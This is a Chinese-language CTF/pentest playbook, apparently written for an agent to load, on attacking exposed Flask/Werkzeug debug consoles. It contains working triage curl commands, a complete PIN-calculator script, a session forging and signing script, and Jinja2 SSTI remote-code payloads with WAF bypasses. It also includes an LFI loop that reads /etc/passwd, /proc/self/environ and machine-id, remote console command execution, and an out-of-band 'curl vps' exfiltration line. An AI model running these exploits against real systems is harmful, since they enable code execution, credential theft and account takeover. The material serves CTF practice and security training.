---
title: Flask/Werkzeug 调试控制台：PIN 计算、路径泄露与 Session 伪造
categories: ["web"]
topics: ["Werkzeug Debugger", "Flask PIN", "SECRET_KEY 伪造", "Jinja2 SSTI", "Werkzeug console"]
signals: ["werkzeug", "console", "__debugger__", "flask", "SECRET_KEY", "session"]
load_when: 目标页面出现 Werkzeug 调试页（/console 或报错堆栈），需要推导 PIN、伪造 session 或做模板注入时。
---

# Flask/Werkzeug 调试控制台：PIN 计算、路径泄露与 Session 伪造

> **适用版本**：Werkzeug 0.10–2.x 均使用同一套 PIN 算法（2.0 起 `get_machine_id` 逻辑对容器场景有调整）；Flask 0.10–3.x 的 session 签名格式一致（itsdangerous `TimestampSigner`）。Jinja2 2.10–3.1 的 SSTI 链基本通用。
> **最后更新**：2026-12-06
> **覆盖**：Werkzeug `/console` PIN 六元组推导、machine-id/MAC/用户名的获取方式、debugger 路径泄露、已知 SECRET_KEY 的 session 伪造、Jinja2 模板注入与 flask session 解码
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Werkzeug 调试器一旦暴露，等于给了「带 PIN 门禁的任意代码执行」。它只在 `app.run(debug=True)` 且未被反代拦截时出现，特征是访问任意未定义路由返回一份带堆栈的 HTML，页面里有 `<script>` 引用 `__debugger__`，链接指向 `/console`（或 `/__debugger__?cmd=...`）。

第一信号：

1. 404/500 页面里出现 `Werkzeug` 字样和 traceback（`File "/app/app.py", line 9, in index`）。
2. 访问 `/console` 返回「Console is locked」+ PIN 输入框。
3. 页面源码里能搜到 `__debugger__`、`SECRET =`、`/console?__debugger__=yes&cmd=`。
4. 响应头 `Server: Werkzeug/2.0.3 Python/3.10.4`，直接给版本。

5 分钟命令清单（bash）：

```bash
T=http://target:5000

# 1) 触发一次 500，拿 traceback 和绝对路径
curl -sS "$T/__nonexistent__" | grep -oE 'File "[^"]+"' | sort -u | head
curl -sS "$T/console" -o /tmp/c.html -w '%{http_code}\n'
grep -oE '__debugger__|SECRET|Werkzeug [0-9.]+' /tmp/c.html | sort -u

# 2) 探测 debugger 的隐藏命令入口（PIN 锁定时的报错会泄露路径）
curl -sS "$T/console?__debugger__=yes&cmd=resource&f=style.css" -o /dev/null -w '%{http_code}\n'
curl -sS "$T/console?__debugger__=yes&cmd=print_pin" -o /dev/null -w '%{http_code}\n'

# 3) 判断是否 Flask、是否带 secret
curl -sS -I "$T/" | grep -iE 'server|set-cookie'
```

| 现象 | 推断 |
| --- | --- |
| 404 页面带完整 traceback，含 `/app/app.py` | 开了 debug，可推 PIN，`modfile` 已有 |
| `/console` 返回 200 + PIN 输入框 | 标准 Werkzeug console，只差 PIN |
| `/console` 返回 404 但 404 页面是调试页 | 反代只屏蔽了 `/console`，试 `/console?__debugger__=yes&cmd=...` |
| 响应头 `Server: Werkzeug/x.y` 且版本 ≥2.2 | 仍需 PIN，但 2.x 的 `get_machine_id` 拼 cgroup，算法细节别用老脚本 |
| `Set-Cookie: session=eyJ...` | Flask 默认签名 cookie，可离线解码，SECRET_KEY 泄露即可伪造 |
| 无 traceback、无 Werkzeug 头 | 不是 Flask 或 debug 关了，转去别的手法 |

> 「404 页面必带 traceback」**已验证**于 `debug=True`；「反代只屏蔽 /console」**需实测**，很多环境直接 403。

## 核心知识点

### PIN 的六元组构成

Werkzeug `DebuggedApplication.get_pin_and_cookie_name()` 里，PIN 由 6 个 bit 串接后做 SHA1 派生：

```python
probably_public_bits = [
    username,                                              # getpass.getuser()
    modname,                                               # app.__module__，通常 "flask.app"
    getattr(app, "__name__", type(app).__name__),           # 通常 "Flask"
    getattr(mod, "__file__", None),                        # /usr/local/lib/python3.8/site-packages/flask/app.py
]
private_bits = [
    str(uuid.getnode()),                                   # MAC 地址的 48 位整数形式
    get_machine_id(),                                      # /etc/machine-id（或 boot_id）+ cgroup 末段
]
```

派生代码（照抄，不要自己改顺序）：

```python
h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode("utf-8")
    h.update(bit)
h.update(b"cookiesalt")
cookie_name = f"__wzd{h.hexdigest()[:20]}"
h.update(b"pinsalt")
num = f"{int(h.hexdigest(), 16):09d}"[:9]
pin = "-".join([num[:3], num[3:6], num[6:]])   # 形如 123-456-789
```

**要点**：6 个 bit 的顺序固定；`cookiesalt` 与 `pinsalt` 是字面量；`num` 是 SHA1 十六进制转十进制后取前 9 位、不足 9 位左补零，再按 3-3-3 分组。任何一步写错都会得到「PIN 错误」，而不是报错——这是最花时间的坑。

### 六个 bit 的获取方式

| bit | 含义 | 常见获取路径 |
| --- | --- | --- |
| username | 运行进程的用户名 | `/proc/self/environ` 里的 `USER`、`/etc/passwd` 最后一个可登录用户、traceback 里的路径（`/home/ctf/app.py` → `ctf`）、`/proc/self/status` 的 `Uid` 再对照 passwd |
| modname | 模块名 | 恒为 `flask.app`（`app = Flask(__name__)` 时）；若用了工厂函数仍通常是它 |
| appname | 应用对象名 | 恒为 `Flask`（`getattr(app,"__name__",...)` 取的是实例属性，Flask 实例没有 `__name__`，回落到类名） |
| modfile | flask 包内 `app.py` 的绝对路径 | traceback 里 `File "/usr/local/lib/python3.8/site-packages/flask/app.py"`；或 `python3 -c 'import flask;print(flask.__file__)'` 的同版本镜像 |
| MAC | `uuid.getnode()` 的十进制 | `cat /sys/class/net/eth0/address` → `02:42:ac:11:00:02` → `int(mac.replace(':',''),16)`；容器里也常是 `docker0` 或随机值 |
| machine_id | 机器/容器 ID | `cat /etc/machine-id`（32 位 hex，**无换行**）；容器内追加 `/proc/self/cgroup` 第一行 `/` 之后的部分 |

**machine_id 的坑（Werkzeug ≥1.0）**：`get_machine_id()` 返回的是 `machine_id + cgroup_last_segment` 的**拼接**，不是单独一个。cgroup 行形如 `12:pids:/docker/3f2a...`，取 `/` 分割后的最后一段。老脚本只读 machine-id，在容器里必然算错。

```python
def get_machine_id():
    linux = b""
    for fn in ("/etc/machine-id", "/proc/sys/kernel/random/boot_id"):
        try:
            linux = open(fn, "rb").readline().strip()
        except OSError:
            continue
        if linux:
            break
    try:
        linux += open("/proc/self/cgroup", "rb").readline().strip().rpartition(b"/")[2]
    except OSError:
        pass
    return linux
```

macOS/Windows 分支这里不展开：CTF 靶机几乎全是 Linux 容器。

### debugger 路径泄露（Path Disclosure）

调试页本身就是一个信息泄漏面，即使 PIN 算不出来也值钱：

- traceback 暴露源码绝对路径、行号、`app.py` 内容片段（`File "/app/app.py", line 9, in index` 下面直接跟源码行）。
- `/console` 的 HTML 内嵌 `SECRET = "..."`（这是 debugger 自身的 secret，用于 `/console?__debugger__=yes` 的签名，不是 Flask 的 `SECRET_KEY`，别混）。
- `?__debugger__=yes&cmd=resource&f=...` 能读 debugger 的静态资源，部分版本可越界。
- 报错信息常回显配置：`sqlite3.OperationalError` 里带 DB 绝对路径，`jinja2.exceptions` 里带模板目录，`ImportError` 里带依赖路径。

### 已知 SECRET_KEY 的 session 伪造

Flask session 默认是「签名但不加密」的 cookie：`sessionid` 的值 = `base64url(json).timestamp.hmac`。拿到 `SECRET_KEY`（泄露、弱口令、源码、`{{config}}` 注入）后可以任意改写 session 内容，把 `is_admin`、`user_id`、`role` 改成想要的值，无需登录。

两种用途：

1. **越权**：直接改 `{"user_id": 1, "is_admin": true}`。
2. **构造 pickle 反序列化**（仅当服务端 session 用 `pickle` 序列化，如自定义 `SecureCookieSessionInterface` 或 `SESSION_SERIALIZER`），可 RCE——属**需实测**，默认 Flask 用 JSON。

`flask-unsign` 是最顺手的工具：`--decode` 看明文，`--sign` 重签，`--unsign` 跑字典。

### Jinja2 模板注入的判定与利用

判定：输入 `{{7*7}}` 回显 `49` 即中；`${7*7}`（Jinja 不支持）无回显属正常。Jinja2 的利用链围绕「从字符串拿到 `__class__` → `__mro__` → `__subclasses__()` → 找到能读文件的类 → 拿 `__globals__` 里的 `__builtins__` → `__import__('os')`」。

最短可行链（Jinja2 2.x/3.x 通用，**已验证**）：

```jinja
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__['os'].popen('cat /flag').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

被 WAF 拦 `os`/`__` 时的绕过：

- 用 `attr` 过滤器：`{{''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')()}}`
- 用 `request.args` 传参：`{{request|attr(request.args.a)|attr(request.args.b)}}`
- 用 `{%print%}` 绕过输出层过滤：`{%print(cycler.__init__.__globals__.os.popen('id').read())%}`
- 用 `join`/`format` 拼关键字：`{{(('__cla'+'ss__'))}}`

### Flask session cookie 的结构与解码

现代 Flask（itsdangerous ≥1.0）的 cookie 形如：

```
eyJ1c2VyX2lkIjoxfQ.ZZ0X1Q.9m2...   # base64url(json).base64url(ts).base64url(hmac)
```

解码步骤：按 `.` 切三段 → 第一段 base64url 解码 → 若以 `\x78\x9c` 开头说明是 zlib 压缩（旧版 Flask 会压缩大 payload）→ 解压后是 JSON。第二段是时间戳（big-endian uint32），第三段是 HMAC-SHA1。

脚本见「工具与脚本模板」的 `flask_session.py`，不依赖第三方库。

## 攻击链与解题流程

### Step 1

**目的**：确认是 Flask + Werkzeug debug，并抓到第一份 traceback（拿 `modfile` 与源码路径）。

**命令**：

```bash
T=http://target:5000
curl -sS "$T/definitely-not-a-route" -o /tmp/tb.html -w '%{http_code}\n'
grep -oE 'File "[^"]+"' /tmp/tb.html | sort -u
grep -nE 'SECRET|console|__debugger__' /tmp/tb.html | head
```

**前提**：`app.run(debug=True)`；访问不存在的路由不会触发 404 的调试页时，试一个会抛异常的参数（`?id=1'`、`/api/1`）。

**失败分支**：

- 返回普通 404，无 traceback → debug 关了，转 session 伪造或 SSTI。
- 返回 500 但 traceback 被 `PROPAGATE_EXCEPTIONS=False` 吞掉 → 找 `/console`，锁定时页面本身仍会渲染。
- 有 CDN/WAF 返回 403 → 试 `X-Forwarded-For: 127.0.0.1`，部分配置按 `TRUSTED_HOSTS`/内网放行。

### Step 2

**目的**：确认 `/console` 可用并锁定 PIN 输入框，同时确认它要的是 6 段式 PIN。

**命令**：

```bash
curl -sS "$T/console" | grep -oE 'PIN|__debugger__|/console\?__debugger__' | sort -u
curl -sS "$T/console?__debugger__=yes&cmd=resource&f=debugger.js" -o /dev/null -w '%{http_code}\n'
```

**前提**：debug 开着；`/console` 没有被反代拦截。

**失败分支**：

- 404 → 试 `/console?__debugger__=yes`、`/__debugger__/console`、把 `/console` 换成大小写变体。
- 200 但页面是登录页 → 不是 Werkzeug，是别的 debug 面板（如 django-debug-toolbar）。
- 一直 400 `Bad Request` → 缺 `__debugger__` 参数或 Referer 校验，用浏览器直接开。

### Step 3

**目的**：收集 PIN 也许需要的 6 个 bit。**这一步是整条链的瓶颈**，通常靠一个任意文件读取（LFI）或 SSTI 补全。

**命令**（有 LFI 时一次性拉全）：

```bash
for f in /etc/machine-id /proc/self/cgroup /proc/self/environ \
         /sys/class/net/eth0/address /proc/self/status /etc/passwd; do
  echo "=== $f"; curl -sS "http://target/download?f=$f" | head -c 500; echo
done
```

没有 LFI 时的替代信息源：

- `username`：traceback 里的路径 `/home/ctf/...` 直接给；或 `/proc/self/cmdline`；或报错里 `PermissionError: [Errno 13] Permission denied: '/home/ctf/app.py'`。
- `modfile`：traceback 中 flask 的 `app.py` 路径；版本不同路径不同（`site-packages/flask/app.py` vs `dist-packages`）。
- MAC：容器的 `eth0` 往往是 `02:42:ac:xx:xx:xx` 或随机；Docker 默认网络下同一网段有规律但**不能猜**。
- machine_id：容器里常与宿主机共享 `/etc/machine-id`，长度 32；若读到的是 64 位则说明是 boot_id。

**失败分支**：

- LFI 只能读固定文件 → 优先 `/etc/machine-id` + `/proc/self/cgroup`，这两者决定 50% 的成功率。
- 完全读不到 machine-id → 试 `WERKZEUG_DEBUG_PIN` 环境变量（`/proc/self/environ` 里若有值，PIN 就是它，直接跳过计算）。
- 读不到 MAC → 若目标是 K8s，`/sys/class/net/eth0/address` 通常可读；实在没有就把 MAC 当未知，用「遍历 MAC」策略（见变体）。

### Step 4

**目的**：离线算出 PIN，本地校验格式（`xxx-xxx-xxx`），再打 `/console`。

**命令**：

```bash
python3 pin.py --user ctf --modname flask.app --appname Flask \
  --modfile /usr/local/lib/python3.8/site-packages/flask/app.py \
  --mac 02:42:ac:11:00:02 --machine-id "$(cat /tmp/machine-id)" \
  --cgroup "$(cat /tmp/cgroup)"
# 输出 123-456-789
```

**前提**：6 个 bit 全部正确；`modfile` 必须是**目标机**的路径（含 Python 版本目录），不是本地的。

**失败分支**：

- PIN 错误 → 逐个 bit 替换重算（写循环遍历 `username`、`modfile` 的常见变体），一次请求只改一个变量。
- `/console` 提示 `Console is locked` 且无输入框 → 需要用 `?__debugger__=yes&cmd=...` 的签名 cookie，先做 Step 5 的 PIN 登录再谈。
- 200 但输入 PIN 后 500 → Werkzeug 版本与算法不匹配（2.2 之后 `get_machine_id` 变了），用对应版本的 `get_pin_and_cookie_name` 源码重算。

### Step 5

**目的**：登录 console，执行命令拿 flag；若 console 不可用则改走 session 伪造 / SSTI。

**命令**：

```bash
# 方式 A：console 里执行（浏览器或 curl 带 __debugger__ 参数）
curl -sS "$T/console?__debugger__=yes&cmd=print_pin" -H "Cookie: __wzd...=..." 
# 登录后命令走 evaluate：
curl -sS "$T/console?__debugger__=yes&cmd=__import__('os').popen('cat /flag').read()&frm=0&s=..."
```

```bash
# 方式 B：SECRET_KEY 已知，直接伪造管理员 session
flask-unsign --sign --cookie "{'user_id': 1, 'is_admin': True}" --secret 'dev-secret-key'
curl -sS "$T/admin" -H "Cookie: session=<上面输出>"
```

**前提**：方式 A 需要 PIN 正确；方式 B 需要 `SECRET_KEY`（源码、`{{config}}`、`.env`、报错、Git 泄露）。

**失败分支**：

- console 命令无回显 → `cmd` 需带 `&frm=0`，且 `s` 是 console 的签名 token；直接浏览器操作更省事。
- session 伪造后仍 401 → 服务端用 `FLASK_SECRET_KEY` 之外的 key，或 session 是服务端存储（`SESSION_TYPE=redis`），cookie 里没有数据。
- session 解码是 `{'_fresh': True, ...}` 但没有权限字段 → 需要先把 `user_id` 改成存在的管理员 id，盲猜 1/2/1000。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| PIN 计算用 `boot_id` 而非 machine-id | 容器无 `/etc/machine-id` | 读 `/proc/sys/kernel/random/boot_id`，注意每次重启会变 |
| cgroup v2 格式 | 新内核容器 | `/proc/self/cgroup` 是 `0::/`，末段为空 → machine_id 无后缀 |
| MAC 未知 | 无文件读取 | 枚举 `02:42:ac:11:00:0{0..9}` 等 docker 网段，逐个算 PIN（每次尝试约 1 请求） |
| `WERKZEUG_DEBUG_PIN` 环境变量 | 镜像预置 | 值就是 PIN，读到 environ 直接登录 |
| 反代只屏蔽 `/console` | 常见加固 | 试 `/console?__debugger__=yes&cmd=print_pin`、`//console`、`/console/` |
| PIN 页需要 Referer | Werkzeug 2.x | 请求头带 `Referer: http://target/` |
| `SECRET_KEY` 在源码里是弱值 | 靶机常见 | `secret`、`dev`、`changeme`、`flask-secret` 先用 `flask-unsign --unsign` 字典跑 |
| session 用 pickle | 自定义 session 接口 | 签名后构造 `pickle.dumps` 载荷，属 RCE，需实测 |
| SSTI 过滤 `__` | WAF | `attr` 过滤器 + `request.args` 拆分关键字 |
| SSTI 过滤 `.` 与 `[]` | WAF | `|attr('__class__')`、`|map`/`|select` 间接调用 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| python3 | ≥3.8 | 算 PIN、解 session | 纯标准库即可 |
| flask-unsign | ≥1.0 | session 解码/重签/爆破 | `pip install flask-unsign` |
| tplmap / SSTImap | 最新 | SSTI 自动检测 | 手动更快时别用 |
| Burp Suite | ≥2023 | 改 cookie、重放 | 可选 |
| jq | ≥1.6 | 解析 JSON session | 可选 |

### 模板一：PIN 计算器（含变体枚举）

```python
#!/usr/bin/env python3
# pin.py --user ctf --modname flask.app --appname Flask \
#        --modfile /usr/local/lib/python3.8/site-packages/flask/app.py \
#        --mac 02:42:ac:11:00:02 --machine-id 3f2a... --cgroup ""
import argparse, hashlib, itertools

def mac_to_int(mac):
    return int(mac.replace(":", "").replace("-", ""), 16)

def pin(username, modname, appname, modfile, mac_int, machine_id):
    pub = [username, modname, appname, modfile]
    priv = [str(mac_int), machine_id]
    h = hashlib.sha1()
    for bit in pub + priv:
        if not bit:
            continue
        h.update(bit.encode() if isinstance(bit, str) else bit)
    h.update(b"cookiesalt")
    cookie = "__wzd" + h.hexdigest()[:20]
    h.update(b"pinsalt")
    num = f"{int(h.hexdigest(), 16):09d}"[:9]
    return "-".join([num[:3], num[3:6], num[6:]]), cookie

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--user", required=True)
    p.add_argument("--modname", default="flask.app")
    p.add_argument("--appname", default="Flask")
    p.add_argument("--modfile", required=True)
    p.add_argument("--mac", required=True, help="aa:bb:cc:dd:ee:ff 或十进制")
    p.add_argument("--machine-id", default="")
    p.add_argument("--cgroup", default="", help="cgroup 末段，拼接在 machine-id 后")
    a = p.parse_args()

    mac_int = int(a.mac) if a.mac.isdigit() else mac_to_int(a.mac)
    mid = (a.machine_id + a.cgroup).encode() if a.cgroup else a.machine_id
    code, cookie = pin(a.user, a.modname, a.appname, a.modfile, mac_int, mid)
    print("PIN   :", code)
    print("COOKIE:", cookie)

if __name__ == "__main__":
    main()
```

### 模板二：Flask session 解码/重签（无第三方依赖）

```python
#!/usr/bin/env python3
# flask_session.py decode <cookie>            # 只看内容
# flask_session.py sign <secret> '<json>'     # 重签
import base64, hashlib, hmac, json, sys, time, zlib

def b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

def decode(cookie):
    payload, ts, sig = cookie.rsplit(".", 2)
    raw = b64d(payload)
    if raw[:1] == b"\x78":
        raw = zlib.decompress(raw)
    return json.loads(raw), int.from_bytes(b64d(ts), "big"), sig

def sign(secret, obj):
    payload = base64.urlsafe_b64encode(
        json.dumps(obj, separators=(",", ":")).encode()).rstrip(b"=")
    ts = base64.urlsafe_b64encode(int(time.time()).to_bytes(4, "big")).rstrip(b"=")
    mac = hmac.new(secret.encode(), payload + b"." + ts, hashlib.sha1).digest()
    return (payload + b"." + ts + b"." + base64.urlsafe_b64encode(mac).rstrip(b"=")).decode()

if __name__ == "__main__":
    if sys.argv[1] == "decode":
        data, ts, _ = decode(sys.argv[2])
        print(json.dumps(data, ensure_ascii=False, indent=2), "ts=", ts)
    else:
        print(sign(sys.argv[2], json.loads(sys.argv[3])))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 忘了拼 cgroup 末段 | PIN 恒错，且换用户/路径都不对 | 打印中间值 `machine_id+cgroup`，与 `get_machine_id()` 源码逐行对照 |
| 用本地 `flask/app.py` 路径 | PIN 恒错 | `modfile` 必须是目标的绝对路径（含 `python3.x/site-packages`） |
| `num` 未左补零 | 只得到 8 位，格式不对 | `f"{n:09d}"`，再 `[:9]` |
| 把 debugger 的 `SECRET` 当 Flask `SECRET_KEY` | session 签名校验失败 | debugger secret 只用于 `/console` 的 `s` 参数 |
| session 的 payload 被压缩 | 直接 `json.loads` 报 `UnicodeDecodeError` | 判断首字节 `0x78` 再 `zlib.decompress` |
| 时间戳段当普通 base64 | `int.from_bytes` 报错 | itdangerous 用 4 字节大端，需 `b64d(ts)` |
| Jinja2 3.x 上 `__globals__` 找不到 os | 属性不存在 | 换 `lipsum.__globals__['os']` 或 `cycler` |
| WAF 拦 `{{` 或 `{%` | 页面原样回显 | 用 `{%print(7*7)%}`、`{{'7'|int*7}}` 判断是否真过滤 |
| SSE/JSON 接口里 SSTI 不回显 | 误判为无注入 | 用带外（`os.popen('curl vps')`）或写文件再读 |

## 进阶方向

- **PIN 自动化枚举**：把 `username`、`modfile`、MAC、cgroup 组合成小字典，脚本并发试 `/console`，单机可到每秒数十次（Werkzeug 无锁定）。
- **`WERKZEUG_DEBUG_PIN=off`**：部分部署直接关闭 PIN，此时 `/console` 无需输入——先试再说。
- **session 反序列化**：Flask-Session 用 `pickle` 存储时，伪造签名 cookie 可反序列化 RCE；确认方式是源码里的 `SESSION_SERIALIZER` 或 `pickle.loads`。
- **SSTI 到 RCE 的稳定链**：Jinja2 sandbox（`SandboxedEnvironment`）下 `__globals__` 被禁，可尝试 `{%include%}` 读文件、`config` 泄漏 key 后伪造 session 反过来打。
- **源码审计**：`app.run(debug=True, host='0.0.0.0')`、`secret_key = "..."` 硬编码、`render_template_string(user_input)` 是三个最常见的成因。

## 参考来源

1. Werkzeug 官方源码 `debug/__init__.py`（get_pin_and_cookie_name） — https://github.com/pallets/werkzeug/blob/main/src/werkzeug/debug/__init__.py（访问于 2026-12-06）
2. Werkzeug 文档 — Debugging Application — https://werkzeug.palletsprojects.com/en/stable/debug/（访问于 2026-12-06）
3. Pallets Flask 文档 — Sessions — https://flask.palletsprojects.com/en/stable/quickstart/#sessions（访问于 2026-12-06）
4. itsdangerous 文档 — Signers — https://itsdangerous.palletsprojects.com/en/stable/concepts/（访问于 2026-12-06）
5. Pallets Jinja2 文档 — Sandbox — https://jinja.palletsprojects.com/en/stable/sandbox/（访问于 2026-12-06）
6. flask-unsign 项目 — https://github.com/Paradoxis/Flask-Unsign（访问于 2026-12-06）
7. PayloadsAllTheThings — Flask / Jinja2 SSTI — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection（访问于 2026-12-06）
8. HackTricks — Flask 章节 — https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/flask.html（访问于 2026-12-06）
